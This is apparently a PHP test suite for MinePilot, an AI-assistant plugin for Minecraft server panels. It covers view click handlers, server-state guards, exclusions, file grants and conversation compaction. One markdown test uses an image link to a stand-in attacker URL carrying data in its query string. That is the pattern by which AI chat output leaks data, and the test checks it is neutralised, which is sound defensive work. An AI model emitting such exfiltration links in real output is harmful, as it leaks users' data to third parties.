<?php

// MinePilot — AI assistant for Minecraft servers on Pelican Panel.
// Copyright (C) 2026 IanFengris. Licensed under GPL-3.0-only with additional
// terms; see LICENSE and NOTICE in the project root.
declare(strict_types=1);

use App\Enums\ServerState;
use App\Models\User;
use Filament\Facades\Filament;
use Filament\Notifications\Notification;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Facades\Storage;
use Livewire\Livewire;
use MinePilot\Connections\ConnectionService;
use MinePilot\Connections\Contracts\OAuthConnector;
use MinePilot\Connections\Contracts\UrlValidator;
use MinePilot\Conversation\Compaction\SummaryModel;
use MinePilot\Conversation\ConversationState;
use MinePilot\Conversation\StoredMessage;
use MinePilot\Enums\MessageRole;
use MinePilot\Enums\PendingType;
use MinePilot\Enums\ProviderType;
use MinePilot\Filament\App\Pages\AiConnections;
use MinePilot\Filament\Server\Support\AssistantAssets;
use MinePilot\Filament\Server\Support\AssistantContext;
use MinePilot\Filament\Server\Support\MessagePresenter;
use MinePilot\Plans\ConversationRef;
use MinePilot\Support\Net\ResolvingUrlValidator;
use MinePilot\Tests\Fakes\FakeOAuthConnector;
use MinePilot\Tests\Feature\Assistant\AssistantFixture as A;
use MinePilot\Tests\Feature\Compaction\FakeSummaryModel;
use MinePilot\Tests\Feature\Executor\ExecutorFixture;
use MinePilot\Tests\Unit\Connections\ArrayHostResolver;
use Symfony\Component\HttpKernel\Exception\HttpException;

test('test_blade_component_tags_never_use_the_js_directive', function () {
    foreach (File::allFiles(dirname(__DIR__, 3).'/resources/views') as $file) {
        preg_match_all('/<x-(?:"[^"]*"|\'[^\']*\'|[^>"\'])*>/s', (string) file_get_contents($file->getPathname()), $tags);
        foreach ($tags[0] as $tag) {
            expect(str_contains($tag, '@js('))->toBeFalse($file->getFilename().': '.$tag);
        }
    }
});

test('test_read_and_mode_switch_cards_render_working_click_handlers', function () {
    $f = A::make();
    A::pending($f, PendingType::ReadRequest, ['paths' => ['a.txt'], 'reason' => 'r']);
    A::page($f)->assertDontSeeHtml('@js(')->assertSeeHtml("answerRead('pending-1', true");

    A::pending($f, PendingType::ModeSwitch, ['to' => 'agent', 'reason' => 'r']);
    A::page($f)->assertDontSeeHtml('@js(')->assertSeeHtml("answerModeSwitch('pending-1', false");
});

test('test_connections_page_renders_working_click_handlers', function () {
    app()->instance(OAuthConnector::class, new FakeOAuthConnector());
    app()->instance(UrlValidator::class, new ResolvingUrlValidator(new ArrayHostResolver()));
    $user = User::factory()->create();
    app(ConnectionService::class)->connectWithApiKey($user, ProviderType::OpenAi, 'sk-render-test-0123456789');
    Filament::setCurrentPanel(Filament::getPanel('app'));

    Livewire::actingAs($user)->test(AiConnections::class)
        ->assertDontSeeHtml('@js(')
        ->assertSeeHtml("mountAction('test', JSON.parse(");
});

test('test_markdown_never_renders_images_and_links_are_isolated', function () {
    $html = app(MessagePresenter::class)->html(
        "![secret](https://attacker.example/?d=abc) [docs](https://example.org) <img src=x> [![b](https://a.example/b.png)](https://c.example)",
    );

    expect($html)->not->toContain('<img')
        ->and($html)->toContain('secret (https://attacker.example/?d=abc)')
        ->and($html)->toContain('target="_blank"')
        ->and($html)->toContain('rel="noopener noreferrer nofollow"');
});

test('test_the_plugin_stylesheet_covers_the_classes_of_the_views', function () {
    $css = (new AssistantAssets())->styleTag();

    foreach (['.mp-diff__line--add', '.mp-meter__bar--near', '.mp-pill--waiting', '.mp-box__summary', '.mp-cards'] as $class) {
        expect($css)->toContain($class);
    }
});

test('test_a_server_in_conflict_state_refuses_page_actions', function () {
    $f = A::make();
    $f->server->forceFill(['status' => ServerState::Suspended])->save();
    $this->actingAs(\App\Models\User::query()->findOrFail($f->server->owner_id));

    expect(fn () => (new AssistantContext())->server($f->server->id))->toThrow(HttpException::class)
        ->and((new AssistantContext())->server($f->server->id, viewOnly: true)->id)->toBe($f->server->id);
});

test('test_a_server_in_conflict_state_is_never_written_by_a_plan', function () {
    $f = new ExecutorFixture();
    $f->gateway->put('a.txt', 'old');
    $f->approve([ExecutorFixture::writeStep(0, 'a.txt', 'new', 'old')]);
    $f->server->forceFill(['status' => ServerState::Suspended])->save();

    $f->run();

    expect($f->gateway->readFile($f->server, 'a.txt'))->toBe('old');
});

test('test_the_user_can_add_and_remove_exclusions', function () {
    $f = A::make();
    $state = $f->state();

    A::page($f)
        ->set('exclusionDraft', 'plugins/Essentials')
        ->call('addExclusion', $state->id, $state->runId)
        ->assertSet('exclusionDraft', '')
        ->assertSee('plugins/Essentials')
        ->assertDontSeeHtml('@js(');
    expect($f->state()->exclusions)->toBe(['plugins/Essentials']);

    A::page($f)->call('removeExclusion', 'plugins/Essentials', $state->id, $state->runId);
    expect($f->state()->exclusions)->toBe([]);
});

test('test_a_stale_tab_cannot_clear_exclusions', function () {
    $f = A::make();
    $state = $f->state();
    $f->chat()->addExclusion($f->user, $f->server, ConversationRef::of($state), '*.yml');

    A::page($f)->call('clearExclusions', $state->id, 'old-run');

    Notification::assertNotified(__('minepilot::chat.errors.stale_answer'));
    expect($f->state()->exclusions)->toBe(['*.yml']);
});

test('test_a_picked_file_is_previewed_before_sending_and_removal_takes_back_the_grant', function () {
    Storage::fake('local');
    $f = A::make();
    $f->base->gateway->put('server.properties', 'motd=hi');
    $attachment = $f->chat()->attachServerFile($f->user, $f->server, 'server.properties');
    expect($f->state()->hasReadGrant('server.properties'))->toBeTrue()
        ->and($f->chat()->previewSharedData($f->user, $f->server, [$attachment->id]))->toHaveCount(1);

    $f->chat()->removeAttachment($f->user, $f->server, $attachment->id);

    expect($f->state()->hasReadGrant('server.properties'))->toBeFalse()
        ->and($f->chat()->previewSharedData($f->user, $f->server, [$attachment->id]))->toBe([])
        ->and(Storage::disk('local')->allFiles('minepilot/attachments'))->toBe([]);
});

test('test_compact_now_reports_its_result', function () {
    $f = A::make();
    // The real summary model reads the connection from the database; answer from the scripted AI instead.
    app()->instance(SummaryModel::class, new FakeSummaryModel($f->adapter));
    A::page($f)->call('compactNow');
    Notification::assertNotified(__('minepilot::assistant.notifications.nothing_to_do'));

    $f->store()->update($f->user->id, $f->server->id, static function (ConversationState $s): void {
        foreach (range(1, 10) as $i) {
            $s->messages[] = new StoredMessage('m'.$i, MessageRole::User, 'message '.$i, now()->toImmutable());
        }
    });
    $f->adapter->queueText('A summary');

    A::page($f)->call('compactNow');

    Notification::assertNotified(__('minepilot::assistant.notifications.compacted'));
    expect($f->state()->summary)->toContain('A summary');
});
